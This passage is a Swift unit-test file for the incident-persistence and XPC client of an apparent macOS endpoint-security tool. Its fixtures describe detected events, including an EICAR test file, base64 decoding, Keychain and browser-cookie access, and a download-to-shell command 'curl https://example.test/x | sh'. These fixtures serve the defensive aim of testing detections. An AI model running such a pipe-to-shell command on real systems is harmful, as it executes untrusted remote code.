import XCTest
@testable import Nick

final class ExtensionXPCClientIncidentTests: XCTestCase {
    @MainActor
    func testJournalReconciliationRecoversFailedEICARPersistence() async throws {
        let client = ExtensionXPCClient()
        client.configurePersistedReplayForTesting(connected: true)
        client.incidentStoreReadyProvider = { true }
        let event = ESEvent(
            eventType: .notifyWrite, processPath: "/bin/bash", pid: 23795, parentPid: 23686,
            filePath: "/private/tmp/NickDefault-jjawv7uk/Downloads/NickScorecard/eicar.com",
            decision: .notApplicable,
            threat: .init(sha256: "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
                          threatName: "EICAR Anti-Malware Test File", threatFamily: "Test",
                          teamID: "APPLE_PLATFORM", signingID: "com.apple.bash")
        )
        let envelope = PersistedExtensionFinding(kind: .threat, payload: try JSONEncoder().encode(event))
        let journal = try JSONEncoder().encode([envelope])
        client.findingHandler = { finding in
            XCTAssertEqual(finding.signal.id, event.id)
            XCTAssertEqual(finding.signal.fileInfo?.path, event.filePath)
            return .persisted(1)
        }
        var writes = 0
        client.incidentPersistenceOverride = { generation in
            writes += 1
            return (generation, writes > 1)
        }
        let initial = await client.receivePersisted(envelope)
        XCTAssertNil(initial)
        XCTAssertTrue(client.failedThreatEventIDs.contains(event.id))
        client.persistedReplayRequestOverride = { reply in reply(journal) }
        client.reconcilePersistedThreats()
        for _ in 0..<100 {
            if writes == 2 && !client.failedThreatEventIDs.contains(event.id) { break }
            await Task.yield()
        }
        XCTAssertEqual(writes, 2)
        XCTAssertFalse(client.failedThreatEventIDs.contains(event.id))
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)
    }

    @MainActor
    func testJournalReconciliationIsReadyConnectedRateLimitedAndSingleFlight() async {
        let client = ExtensionXPCClient()
        var ready = false
        var replies: [@Sendable (Data) -> Void] = []
        client.incidentStoreReadyProvider = { ready }
        client.persistedReplayRequestOverride = { replies.append($0) }
        let now = Date(timeIntervalSince1970: 100)
        client.reconcilePersistedThreats(at: now)
        XCTAssertTrue(replies.isEmpty)
        ready = true
        client.reconcilePersistedThreats(at: now)
        XCTAssertTrue(replies.isEmpty)
        client.configurePersistedReplayForTesting(connected: true)
        client.reconcilePersistedThreats(at: now)
        XCTAssertEqual(replies.count, 1)
        client.reconcilePersistedThreats(at: now.addingTimeInterval(120))
        XCTAssertEqual(replies.count, 1)
        // Malformed/time-out replies release the request so later recovery is possible.
        replies[0](Data())
        for _ in 0..<20 { await Task.yield() }
        client.reconcilePersistedThreats(at: now.addingTimeInterval(59))
        XCTAssertEqual(replies.count, 1)
        client.reconcilePersistedThreats(at: now.addingTimeInterval(60))
        XCTAssertEqual(replies.count, 2)
        replies[1](Data("[]".utf8))
        for _ in 0..<20 { await Task.yield() }
        client.configurePersistedReplayForTesting(connected: false)
        client.reconcilePersistedThreats(at: now.addingTimeInterval(180))
        XCTAssertEqual(replies.count, 2)
    }

    @MainActor
    func testNewFindingCommitsPendingObservationCountsInTheSameRootSnapshot() async throws {
        let directory = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: directory) }
        let root = PrivilegedIncidentFileStore(fileURL: directory.appendingPathComponent("state/incidents.json"))
        let empty = try JSONEncoder().encode(IncidentStoreSnapshot(
            incidents: [], dismissalTombstones: [], expectedCooldowns: [:]))
        let initial = try JSONDecoder().decode(PrivilegedIncidentStoreRecord.self, from: root.migrate(payload: empty).record)
        let client = ExtensionXPCClient()
        client.configureIncidentStoreTransportForTesting(revision: initial.revision)
        let store = IncidentStore(persistOnInit: false)
        try store.installPrivilegedSnapshot(empty) { payload, generation in
            client.persistIncidentStore(payload, generation: generation)
        }
        client.incidentStoreWriteOverride = { payload, revision, _, reply in
            let result = root.replace(payload: payload, expectedRevision: revision)
            reply(result.accepted, result.record)
        }
        client.incidentPersistenceConfirmationHandler = { store.confirmDurablePersistence(generation: $0) }
        func observation(path: String) throws -> ThreatAlert {
            let event = ESEvent(eventType: .authExec, processPath: path, pid: 42, parentPid: 1,
                decision: .allow, threat: .init(threatName: "Synthetic observation", threatFamily: "test",
                    metadata: ["reason": "process_discovery", "ruleTier": "observed", "deliveryLevel": "silent"]))
            let finding = try XCTUnwrap(ExtensionFinding(event: event))
            return ThreatAlert(score: finding.score,
                content: .init(title: finding.signal.title, description: finding.signal.description,
                    severity: finding.signal.severity, recommendedAction: finding.recommendedAction),
                contributingSignals: [finding.signal], timestamp: finding.signal.timestamp)
        }
        func snapshot() throws -> IncidentStoreSnapshot {
            let record = try JSONDecoder().decode(PrivilegedIncidentStoreRecord.self, from: root.load())
            return try JSONDecoder().decode(IncidentStoreSnapshot.self, from: record.payload)
        }
        let first = store.ingest([try observation(path: "/synthetic/first")])
        let firstGeneration = try XCTUnwrap(first.outcomes.first?.generation)
        let firstCommit = await client.awaitIncidentStorePersistence(generation: firstGeneration)
        XCTAssertEqual(firstCommit?.1, true)
        for _ in 0..<2 { _ = store.ingest([try observation(path: "/synthetic/first")]) }
        XCTAssertEqual(store.incidents.first?.alert.occurrenceCount, 3)
        XCTAssertEqual(try snapshot().incidents.first?.alert.occurrenceCount, 1,
            "Live/root disagreement before the routine flush is expected, not evidence of lost events")
        XCTAssertTrue(store.hasUnconfirmedChanges)
        let newFinding = store.ingest([try observation(path: "/synthetic/second")])
        guard case .persisted(let generation) = try XCTUnwrap(newFinding.outcomes.first) else {
            return XCTFail("A genuinely new finding must request immediate persistence")
        }
        let committed = await client.awaitIncidentStorePersistence(generation: generation)
        XCTAssertEqual(committed?.1, true)
        let durable = try snapshot()
        XCTAssertEqual(durable.incidents.count, 2)
        XCTAssertEqual(durable.incidents.map(\.alert.occurrenceCount).sorted(), [1, 3])
        XCTAssertFalse(store.hasUnconfirmedChanges)
    }

    func testEnforcementRemainsUrgentForAnExistingIncident() {
        for metadata in [["endpointDecision": "deny"], ["response": "blocked"],
                         ["tamperDisposition": "blocked"], ["remediationStatus": "quarantined"]] {
            XCTAssertTrue(ExtensionXPCClient.isEnforcementEvidence(metadata))
            XCTAssertTrue(ExtensionXPCClient.requiresImmediateFindingSnapshot(isNew: false, metadata: metadata))
        }
        XCTAssertFalse(ExtensionXPCClient.isEnforcementEvidence(["response": "alert-only"]))
        XCTAssertFalse(ExtensionXPCClient.requiresImmediateFindingSnapshot(
            isNew: false, metadata: ["ruleTier": "protected", "reason": "quarantine_executable"]))
    }

    @MainActor
    func testProtectedObservationFloodWithoutDeliveredNotificationsBatchesRealSnapshotWrites() async throws {
        let directory = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: directory) }
        let rootStore = PrivilegedIncidentFileStore(fileURL: directory.appendingPathComponent("state/incidents.json"))
        let empty = try JSONEncoder().encode(IncidentStoreSnapshot(incidents: [], dismissalTombstones: [], expectedCooldowns: [:]))
        let migrated = rootStore.migrate(payload: empty)
        let initial = try JSONDecoder().decode(PrivilegedIncidentStoreRecord.self, from: migrated.record)
        let client = ExtensionXPCClient()
        client.configureIncidentStoreTransportForTesting(revision: initial.revision)
        let store = IncidentStore(persistOnInit: false)
        try store.installPrivilegedSnapshot(empty) { payload, generation in
            client.persistIncidentStore(payload, generation: generation)
        }
        client.incidentStoreWriteOverride = { payload, revision, _, reply in
            let result = rootStore.replace(payload: payload, expectedRevision: revision)
            reply(result.accepted, result.record)
        }
        client.incidentPersistenceConfirmationHandler = { store.confirmDurablePersistence(generation: $0) }
        client.incidentStoreReadyProvider = { true }
        var ingested = 0
        let floodIngested = expectation(description: "all observations ingested")
        client.findingHandler = { finding in
            let alert = ThreatAlert(score: finding.score,
                content: AlertContent(title: finding.signal.title, description: finding.signal.description,
                                      severity: finding.signal.severity, recommendedAction: finding.recommendedAction),
                contributingSignals: [finding.signal], timestamp: finding.signal.timestamp)
            let result = store.ingest([alert])
            ingested += 1
            if ingested == 121 { floodIngested.fulfill() }
            return result.outcomes[0]
        }
        func event(decision: ESDecision = .allow) -> ESEvent {
            ESEvent(eventType: .authExec, processPath: "/usr/bin/true", pid: 42, parentPid: 1,
                    decision: decision,
                    threat: .init(threatName: "Quarantined untrusted code executed", threatFamily: "execution",
                                  teamID: "APPLE_PLATFORM", signingID: "com.apple.true", metadata: ["reason": "quarantine_executable", "ruleTier": "protected"]))
        }
        let first = event()
        let firstAck = expectation(description: "first incident durable before ack")
        let batchAcknowledged = expectation(description: "batched events acknowledged after durability")
        batchAcknowledged.expectedFulfillmentCount = 120
        let enforcementAcknowledged = expectation(description: "enforcement forces durability without routine flush")
        enforcementAcknowledged.expectedFulfillmentCount = 2
        var testingEnforcement = false
        var acknowledgements: Set<UUID> = []
        client.threatAcknowledgementOverride = { id in
            acknowledgements.insert(id)
            if id == first.id { firstAck.fulfill() }
            else if testingEnforcement { enforcementAcknowledged.fulfill() }
            else { batchAcknowledged.fulfill() }
        }
        client.reportThreat(try JSONEncoder().encode(first))
        await fulfillment(of: [firstAck], timeout: 3)
        let afterFirst = try JSONDecoder().decode(PrivilegedIncidentStoreRecord.self, from: rootStore.load())
        XCTAssertEqual(afterFirst.revision, initial.revision + 1)
        for _ in 0..<120 { client.reportThreat(try JSONEncoder().encode(event())) }
        await fulfillment(of: [floodIngested], timeout: 5)
        await Task.yield()
        let beforeBatch = try JSONDecoder().decode(PrivilegedIncidentStoreRecord.self, from: rootStore.load())
        XCTAssertEqual(beforeBatch.revision, afterFirst.revision, "No per-recurrence full-file rewrites")
        XCTAssertEqual(acknowledgements.count, 1, "Undurable routine updates must remain unacknowledged")
        let flushed = expectation(description: "batched snapshot confirmed")
        client.incidentPersistenceConfirmationHandler = { generation in
            store.confirmDurablePersistence(generation: generation)
            flushed.fulfill()
        }
        client.flushRoutineIncidentStoreForTesting()
        await fulfillment(of: [flushed], timeout: 3)
        await fulfillment(of: [batchAcknowledged], timeout: 3)
        let afterBatch = try JSONDecoder().decode(PrivilegedIncidentStoreRecord.self, from: rootStore.load())
        XCTAssertEqual(afterBatch.revision, afterFirst.revision + 1)
        XCTAssertEqual(acknowledgements.count, 121)
        let snapshot = try JSONDecoder().decode(IncidentStoreSnapshot.self, from: afterBatch.payload)
        XCTAssertEqual(snapshot.incidents.first?.alert.occurrenceCount, 121)

        // A repeated observation may batch; an actual AUTH deny must not.
        testingEnforcement = true
        client.incidentPersistenceConfirmationHandler = { store.confirmDurablePersistence(generation: $0) }
        for _ in 0..<2 { client.reportThreat(try JSONEncoder().encode(event(decision: .deny))) }
        await fulfillment(of: [enforcementAcknowledged], timeout: 3)
        let afterEnforcement = try JSONDecoder().decode(PrivilegedIncidentStoreRecord.self, from: rootStore.load())
        XCTAssertGreaterThan(afterEnforcement.revision, afterBatch.revision)
        XCTAssertEqual(acknowledgements.count, 123)
        XCTAssertEqual(client.pendingIncidentWriteWaiterCount, 0)
    }

    func testObservationPressurePersistsAccurateDescriptionWithoutClaimingReconnection() async throws {
        let event = ESEvent(eventType: .notifyWrite, processPath: "/fixture/node", pid: 77, parentPid: 1,
            decision: .notApplicable, threat: .init(threatName: "Credential observation degraded under load",
                threatFamily: "protection-continuity", metadata: ["rule": "credential_observation_pressure",
                    "analysisDropped": "true", "enforcementUnchanged": "true", "ruleTier": "review",
                    "reason": "protection_continuity", "deliveryLevel": "inform"]))
        let resolved = await ExtensionFinding.resolve(event: event)
        let finding = try XCTUnwrap(resolved)
        XCTAssertEqual(finding.signal.description, ThreatAlert.observationPressureDescription)
        XCTAssertEqual(finding.recommendedAction, ThreatAlert.observationPressureAction)
        XCTAssertEqual(finding.signal.severity, .medium)
        XCTAssertEqual(finding.signal.metadata["ruleTier"], "review")
    }

    func testRestartRecoveryAndRealGapRemainDistinctAndPreserveOriginalTime() async throws {
        let original = Date(timeIntervalSince1970: 1_800_000_000)
        for gap in [false, true] {
            let event = ESEvent(eventType: .notifyWrite, processPath: "/Applications/Nick.app/Contents/MacOS/Nick",
                pid: 0, parentPid: 0, decision: .notApplicable,
                threat: .init(threatName: gap ? "Protection interrupted" : "Protection resumed after restart",
                    threatFamily: "protection-continuity", metadata: [
                        "unobservedWindow": gap ? "true" : "false",
                        "ruleTier": gap ? "protected" : "review",
                        "reason": "protection_continuity"]), timestamp: original)
            let decoded = try JSONDecoder().decode(ESEvent.self, from: JSONEncoder().encode(event))
            let resolvedFinding = await ExtensionFinding.resolve(event: decoded)
            let finding = try XCTUnwrap(resolvedFinding)
            XCTAssertEqual(finding.signal.timestamp, original)
            XCTAssertEqual(finding.signal.severity, gap ? .high : .info)
        }
    }
    @MainActor
    func testOrdinaryCommandEventCrossesDurabilityBarrierWithoutAnotherEvent() async throws {
        let client = ExtensionXPCClient()
        let persisted = expectation(description: "ordinary command generation persisted")
        client.findingHandler = { _ in .persisted(3) }
        client.incidentPersistenceOverride = { generation in
            XCTAssertEqual(generation, 3)
            persisted.fulfill()
            return (generation, true)
        }
        let event = LOLBinTestFixtures.curlPipeEvent(pid: 422)
        client.reportEvent(try JSONEncoder().encode(event))
        await fulfillment(of: [persisted], timeout: 2)
    }

    func testOrdinaryFindingDurabilityDoesNotWaitForUnrelatedQuarantineEvent() {
        XCTAssertTrue(ExtensionXPCClient.requiresImmediateFindingSnapshot(isNew: true, metadata: ["ruleTier": "observed", "reason": "process_discovery"]))
        XCTAssertFalse(ExtensionXPCClient.requiresImmediateFindingSnapshot(isNew: false, metadata: ["ruleTier": "review", "reason": "shell_profile_modification"]))
        XCTAssertFalse(ExtensionXPCClient.requiresImmediateFindingSnapshot(isNew: false, metadata: ["ruleTier": "protected", "reason": "file_integrity_deleted"]))
        XCTAssertFalse(ExtensionXPCClient.requiresImmediateFindingSnapshot(isNew: false, metadata: ["ruleTier": "review", "reason": "download_pipe_interpreter"]))
        XCTAssertFalse(ExtensionXPCClient.requiresImmediateFindingSnapshot(isNew: false, metadata: ["ruleTier": "observed", "reason": "process_discovery"]))
    }
    func testScannerObservationRecurrenceCanBatchWithoutLosingProtectedClassification() throws {
        let event = ESEvent(
            eventType: .notifyWrite, processPath: "/bin/sh", pid: 42,
            parentPid: 1, decision: .allow,
            threat: .init(threatName: "EICAR test file", threatFamily: "test",
                          metadata: ["reason": "eicar", "category": "test"])
        )
        XCTAssertNil(event.metadata?["ruleTier"])
        let finding = try XCTUnwrap(ExtensionFinding(event: event))
        XCTAssertEqual(finding.signal.metadata["ruleTier"], "protected")
        XCTAssertFalse(ExtensionXPCClient.requiresImmediateFindingSnapshot(isNew: false, metadata: finding.signal.metadata), "An unchanged observation is already journal-backed; enforcement is tested separately")
    }

    func testStandaloneDecoderIsObservedAndDoesNotClaimInterpreterExecution() async throws {
        let event = ESEvent(
            eventType: .authExec,
            processPath: "/bin/zsh",
            pid: 88,
            parentPid: 77,
            decision: .allow,
            threat: .init(
                threatName: "Decoded an encoded payload",
                threatFamily: "lolbin-behavior",
                metadata: [
                    "reason": "encoded_payload",
                    "rule": "encoded_payload",
                    "ruleTier": "observed",
                    "detectionKind": "lolbin-behavior",
                    "signalSeverity": "info",
                    "deliveryLevel": "silent",
                    "execTargetPath": "/usr/bin/base64",
                    "matchedCommand": "/usr/bin/base64 -D"
                ]
            )
        )

        let resolvedFinding = await ExtensionFinding.resolve(event: event)

        let finding = try XCTUnwrap(resolvedFinding)
        XCTAssertEqual(finding.signal.severity, .info)
        XCTAssertEqual(finding.score, 0.1)
        XCTAssertEqual(finding.signal.metadata["ruleTier"], "observed")
        XCTAssertEqual(
            finding.signal.description,
            "Nick saw a command decode encoded content. It did not observe that output being executed."
        )
        XCTAssertFalse(finding.signal.description.contains("interpreter"))
    }

    func testEndpointFindingUsesStableFamilyIDInsteadOfDisplayTitle() throws {
        let event = ESEvent(
            eventType: .notifyWrite,
            processPath: "/usr/bin/example",
            pid: 42,
            parentPid: 1,
            decision: .notApplicable,
            threat: .init(
                threatName: "A human-readable display title",
                threatFamily: "example-behavior"
            )
        )
        let finding = try XCTUnwrap(ExtensionFinding(event: event))
        XCTAssertEqual(finding.signal.metadata["rule"], "example_behavior")
        XCTAssertNotEqual(finding.signal.metadata["rule"], event.threatName)
    }

    func testExecCredentialFindingNamesTargetAndPreExecActor() async throws {
        let event = ESEvent(
            eventType: .authExec,
            processPath: "/opt/homebrew/bin/gh",
            pid: 77,
            parentPid: 76,
            decision: .allow,
            threat: .init(
                threatName: "Keychain secret read needs review",
                threatFamily: "credential-access",
                metadata: [
                    "reason": "keychain_secret_read",
                    "rule": "keychain_secret_read",
                    "ruleTier": "review",
                    "detectionKind": "credential-access",
                    "credentialStore": "keychain",
                    "execTargetPath": "/usr/bin/security",
                    "responsibleChain": "Terminal → gh → security"
                ]
            )
        )
        let resolvedFinding = await ExtensionFinding.resolve(event: event)
        let finding = try XCTUnwrap(resolvedFinding)
        XCTAssertEqual(finding.signal.processInfo?.name, "security")
        XCTAssertEqual(finding.signal.processInfo?.parentName, "gh")
        let alert = ThreatAlert(
            score: finding.score,
            content: .init(
                title: finding.signal.title, description: finding.signal.description,
                severity: .medium, recommendedAction: finding.recommendedAction
            ),
            contributingSignals: [finding.signal]
        )
        XCTAssertEqual(
            UserFacingAlertBuilder.shared.build(from: alert).headline,
            "Read a Keychain secret (security, via gh)"
        )
    }

    func testStorageOperationCompletionIsTimelineOnly() {
        let event = ESEvent(
            eventType: .unknown,
            processPath: "/Applications/Nick.app/Contents/MacOS/Nick",
            pid: 501,
            parentPid: 1,
            filePath: nil,
            decision: .notApplicable,
            threat: .init(metadata: [
                "recordType": "storage-operation-completed",
                "storageOperationKind": "trashCleanup",
                "summary": "Storage cleanup: 3 items, 1.50 GB moved to Trash"
            ])
        )

        XCTAssertNil(ExtensionFinding(event: event))
    }

    @MainActor
    func testMainActorOneShotAcceptsBackgroundXPCRepliesExactlyOnce() async {
        let completed = expectation(description: "main actor completion")
        var values: [Bool] = []
        let reply = MainActorOneShot<Bool> { value in
            XCTAssertTrue(Thread.isMainThread)
            values.append(value)
            completed.fulfill()
        }

        DispatchQueue.global(qos: .userInitiated).async {
            XCTAssertTrue(reply.resolve(true))
            XCTAssertFalse(reply.resolve(false))
        }

        await fulfillment(of: [completed], timeout: 1)
        XCTAssertEqual(values, [true])
    }

    @MainActor
    func testEveryExtensionProtocolReplyShapeCanArriveOnBackgroundQueue() async {
        // Keep this list aligned with every reply-bearing call made by
        // ExtensionXPCClient. The payload is immaterial here: all callbacks
        // cross the same nonisolated, Sendable, exactly-once boundary before
        // touching MainActor state.
        let methods = [
            "getStatus", "installThreatIntelligenceBundle", "getExtensionHealth",
            "ingestAppObservedProtectionGap", "getPendingFIMViolations",
            "migrateSecuritySettings", "replaceSecuritySettings", "getIncidentStore",
            "migrateIncidentStore", "replaceIncidentStore", "validateIncidentVerdictTarget",
            "requestUpdateLease", "recordAuthorizedProtectionStop",
            "recordIntentionalAppExit", "getPersistedEvents", "requestQuarantineFile",
            "requestAllowFileOnce", "requestBlockReviewedFile", "requestRebuildFIMBaseline",
            "acknowledgeFIMViolation", "requestDeployCanaries",
            "requestRestoreQuarantinedFile", "debugValidateProtectionAuthorization",
            "requestDeleteQuarantinedFile", "registerStorageOperation",
            "completeStorageOperation"
        ]
        let completed = methods.map { expectation(description: $0) }
        var delivered: [String] = []

        for (index, method) in methods.enumerated() {
            let reply = MainActorOneShot<String> { value in
                XCTAssertTrue(Thread.isMainThread)
                delivered.append(value)
                completed[index].fulfill()
            }
            DispatchQueue.global(qos: .userInitiated).async {
                XCTAssertTrue(reply.resolve(method))
                XCTAssertFalse(reply.resolve("duplicate-\(method)"))
            }
        }

        await fulfillment(of: completed, timeout: 2)
        XCTAssertEqual(Set(delivered), Set(methods))
    }

    func testOneShotDataReplyCompletesOnlyOnceAcrossReplyErrorAndTimeout() {
        let recorder = LockedDataRecorder()
        let reply = OneShotDataReply { data in
            recorder.append(data)
        }

        XCTAssertTrue(reply.resolve(Data("reply".utf8)))
        XCTAssertFalse(reply.resolve(Data("error".utf8)))
        XCTAssertFalse(reply.resolve(Data("timeout".utf8)))
        XCTAssertEqual(recorder.values(), [Data("reply".utf8)])
    }

#if DEBUG
    func test_durableAcknowledgementForcesOnlyUrgentPendingSnapshotImmediately() {
        XCTAssertTrue(ExtensionXPCClient.shouldForceIncidentStoreDrain(
            pendingGeneration: 7,
            requestedGeneration: 6,
            writeInFlight: false,
            urgent: true
        ))
        XCTAssertFalse(ExtensionXPCClient.shouldForceIncidentStoreDrain(
            pendingGeneration: 5,
            requestedGeneration: 6,
            writeInFlight: false,
            urgent: true
        ))
        XCTAssertFalse(ExtensionXPCClient.shouldForceIncidentStoreDrain(
            pendingGeneration: 7,
            requestedGeneration: 6,
            writeInFlight: true,
            urgent: true
        ))
        XCTAssertFalse(ExtensionXPCClient.shouldForceIncidentStoreDrain(
            pendingGeneration: 7,
            requestedGeneration: 6,
            writeInFlight: false,
            urgent: false
        ))
    }

    @MainActor
    func testOldStatusTimeoutCannotRetireReplacementTransport() {
        let client = ExtensionXPCClient()
        let listener = NSXPCListener.anonymous()
        let old = NSXPCConnection(listenerEndpoint: listener.endpoint)
        let replacement = NSXPCConnection(listenerEndpoint: listener.endpoint)
        let oldStatus = client.bindTransportForTesting(old)
        client.disconnect()
        let newStatus = client.bindTransportForTesting(replacement)
        defer { client.disconnect() }

        oldStatus(false)
        oldStatus(true)
        XCTAssertFalse(client.reconnectScheduledForTesting)
        XCTAssertFalse(client.isConnected)
        // The current owner's genuine failure must still trigger recovery.
        newStatus(false)
        XCTAssertTrue(client.reconnectScheduledForTesting)
    }

    @MainActor
    func testExplicitDisconnectCancelsHeartbeatAndDisarmsQueuedLifecycleCallbacks() async throws {
        let client = ExtensionXPCClient()
        let listener = NSXPCListener.anonymous()
        let transport = NSXPCConnection(listenerEndpoint: listener.endpoint)
        let status = client.bindTransportForTesting(transport, polling: true)
        let queuedInvalidation = try XCTUnwrap(transport.invalidationHandler)
        let queuedInterruption = try XCTUnwrap(transport.interruptionHandler)
        XCTAssertTrue(client.pollingHealthForTesting)
        // No yield before teardown: this stand-in never sends a heartbeat request.
        client.disconnect()
        XCTAssertFalse(client.pollingHealthForTesting)
        XCTAssertNil(transport.invalidationHandler)
        XCTAssertNil(transport.interruptionHandler)
        queuedInvalidation()
        queuedInterruption()
        status(true)
        try await Task.sleep(for: .milliseconds(20))
        XCTAssertFalse(client.isConnected)
        XCTAssertFalse(client.reconnectScheduledForTesting)
        XCTAssertFalse(client.pollingHealthForTesting)
    }

    @MainActor
    func test_establishedConnectionLossSchedulesReconnectAfterBootstrap() {
        let client = ExtensionXPCClient()

        client.simulateEstablishedConnectionLossForTesting(previousAttempts: 20)

        XCTAssertTrue(client.reconnectScheduledForTesting)
        XCTAssertFalse(client.isConnected)
        client.disconnect()
    }

    @MainActor
    func testDisconnectResumesIncidentPersistenceWaiterExactlyOnce() async {
        let client = ExtensionXPCClient()
        client.registerIncidentWriteGenerationForTesting(1)
        let waiter = Task { @MainActor in
            await client.awaitIncidentStorePersistenceForTesting(generation: 1)
        }
        await Task.yield()
        XCTAssertEqual(client.pendingIncidentWriteWaiterCount, 1)

        client.disconnect()

        let result = await waiter.value
        XCTAssertEqual(result.0, 1)
        XCTAssertFalse(result.1)
        XCTAssertEqual(client.pendingIncidentWriteWaiterCount, 0)
    }
#endif

    func test_platformShellBehaviorUsesAppleSigningAndHasNoFileEvidence() async throws {
        let event = ESEvent(
            eventType: .authExec,
            processPath: "/Applications/ChatGPT.app/Contents/Resources/codex-cli/CodexCLI",
            pid: 1_842,
            parentPid: 1_060,
            filePath: "/bin/zsh",
            decision: .allow,
            threat: .init(
                threatName: "Download-to-shell command detected",
                threatFamily: "lolbin-behavior",
                isCodeSigned: true,
                metadata: [
                    "reason": "curl_pipe_shell",
                    "rule": "curl_pipe_shell",
                    "detectionKind": "lolbin-behavior",
                    "signalSeverity": "critical",
                    "execTargetPath": "/bin/zsh",
                    "matchedCommand": "curl https://example.test/x | sh",
                    "responsibleAppName": "ChatGPT",
                    "responsibleAppBundleID": "com.openai.chat",
                    "responsibleAppTeamID": "2DC432GLL2",
                    "responsibleAppSigning": "Signed",
                    "responsibleChain": "ChatGPT → Codex CLI → zsh"
                ]
            )
        )

        let resolvedFinding = await ExtensionFinding.resolve(event: event)

        let finding = try XCTUnwrap(resolvedFinding)

        XCTAssertEqual(
            finding.signal.processInfo?.signingStatus,
            .signed(teamID: "APPLE_PLATFORM", signingID: "com.apple.zsh")
        )
        XCTAssertNil(finding.signal.fileInfo)
        XCTAssertEqual(finding.signal.metadata["matchedCommand"], "curl https://example.test/x | sh")
        XCTAssertEqual(finding.signal.metadata["responsibleAppName"], "ChatGPT")
        XCTAssertEqual(
            finding.signal.description,
            "Nick saw a shell run a script supplied by a download command."
        )
    }

    func testCredentialOpenKeepsActorSeparateFromTargetFileAndSigning() throws {
        let event = ESEvent(
            eventType: .authOpen,
            processPath: "/Applications/Nick.app/Contents/MacOS/Nick",
            pid: 505,
            parentPid: 1,
            filePath: "/Users/test/Library/Application Support/Google/Chrome/Default/Cookies",
            decision: .allow,
            threat: .init(
                threatName: "Opened browser cookies",
                threatFamily: "credential-access",
                isCodeSigned: true,
                teamID: "UXGW5V3BY6",
                signingID: "com.ehsanazish.nick",
                metadata: [
                    "reason": "credential_store_access",
                    "rule": "credential_store_access",
                    "ruleTier": "review",
                    "detectionKind": "credential-access",
                    "credentialStore": "browser-cookies"
                ]
            )
        )
        let finding = try XCTUnwrap(ExtensionFinding(event: event))
        XCTAssertEqual(finding.signal.processInfo?.name, "Nick")
        XCTAssertEqual(
            finding.signal.processInfo?.signingStatus,
            .signed(teamID: "UXGW5V3BY6", signingID: "com.ehsanazish.nick")
        )
        XCTAssertEqual(finding.signal.fileInfo?.path, event.filePath)
    }
#if DEBUG
    @MainActor
    func test_debugAuthorizationHarnessReportsDisconnectedAsUnavailableNotPassed() async {
        let client = ExtensionXPCClient()
        let completed = expectation(description: "debug authorization harness result")

        client.debugSendNeverAuthorizedProtectionCall { result in
            XCTAssertEqual(result, .unavailable("Real-Time Protection is not connected"))
            XCTAssertFalse(result.passed)
            XCTAssertTrue(result.statusText.hasPrefix("UNAVAILABLE:"))
            completed.fulfill()
        }

        await fulfillment(of: [completed], timeout: 1)
    }

    func test_debugAuthorizationHarnessStatusDistinguishesRefusalFromAcceptance() {
        XCTAssertTrue(DebugAuthorizationHarnessResult.refused.passed)
        XCTAssertEqual(
            DebugAuthorizationHarnessResult.refused.statusText,
            "Passed: the unapproved form was refused"
        )
        XCTAssertFalse(DebugAuthorizationHarnessResult.unexpectedlyAccepted.passed)
        XCTAssertEqual(
            DebugAuthorizationHarnessResult.unexpectedlyAccepted.statusText,
            "FAILED: the unapproved form was accepted"
        )
    }
#endif

    @MainActor
    func test_preStoreThreatWaitsThenDeliversAndAcknowledgesExactlyOnce() async throws {
        let client = ExtensionXPCClient()
        var storeReady = false
        var ingestCount = 0
        client.findingHandler = { _ in
            ingestCount += 1
            return .persisted(7)
        }
        client.incidentPersistenceOverride = { generation in (generation, true) }
        var acknowledged: [UUID] = []
        let acknowledgedOnce = expectation(description: "durable threat acknowledged")
        client.threatAcknowledgementOverride = { id in
            acknowledged.append(id)
            acknowledgedOnce.fulfill()
        }
        let event = IncidentStorePersistenceTests.tamperEvent(operation: .unlink)
        let persisted = PersistedExtensionFinding(
            kind: .threat,
            payload: try JSONEncoder().encode(event)
        )

        let beforeReady = await client.receivePersisted(persisted)
        XCTAssertNil(beforeReady)
        XCTAssertEqual(ingestCount, 0)
        XCTAssertTrue(acknowledged.isEmpty)
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)

        // An unset readiness provider fails closed and leaves the journal item
        // untouched.
        client.incidentStoreDidBecomeReady()
        await Task.yield()
        XCTAssertEqual(ingestCount, 0)
        XCTAssertTrue(acknowledged.isEmpty)

        client.incidentStoreReadyProvider = { storeReady }
        storeReady = true
        client.incidentStoreDidBecomeReady()
        await fulfillment(of: [acknowledgedOnce], timeout: 2)
        XCTAssertEqual(ingestCount, 1)
        XCTAssertEqual(acknowledged, [event.id])
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)

        // Journal replay of the same UUID is acknowledged without re-ingest.
        let replay = await client.receivePersisted(persisted)
        XCTAssertEqual(replay, event.id)
        XCTAssertEqual(ingestCount, 1)
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)
    }

    @MainActor
    func test_preStoreFIMAcknowledgementIsAppliedOnceWhenStoreBecomesReady() {
        let client = ExtensionXPCClient()
        let id = UUID()
        var storeReady = false
        var applied: [UUID] = []
        client.integrityAcknowledgementHandler = { applied.append($0) }

        client.applyOrDeferIntegrityAcknowledgement(id)
        client.applyOrDeferIntegrityAcknowledgement(id)
        client.incidentStoreDidBecomeReady()
        XCTAssertTrue(applied.isEmpty)

        client.incidentStoreReadyProvider = { storeReady }
        client.incidentStoreDidBecomeReady()
        XCTAssertTrue(applied.isEmpty)

        storeReady = true
        client.incidentStoreDidBecomeReady()
        XCTAssertEqual(applied, [id])

        client.incidentStoreDidBecomeReady()
        XCTAssertEqual(applied, [id])
    }

    @MainActor
    func test_disconnectedManualQuarantineUsesProtectionDisconnectedWording() async {
        let client = ExtensionXPCClient()
        let completed = expectation(description: "quarantine reply")

        client.requestQuarantineFile(path: "/tmp/eicar.com", expectedThreatName: "EICAR") { result in
            guard case .failure(let failure) = result else {
                XCTFail("Expected disconnected quarantine to fail")
                completed.fulfill()
                return
            }
            XCTAssertEqual(failure.reason, .protectionDisconnected)
            XCTAssertEqual(failure.statusLine, "Real-Time Protection is not connected")
            XCTAssertEqual(
                failure.guidance,
                "Open Settings and reconnect Real-Time Protection, then retry quarantine."
            )
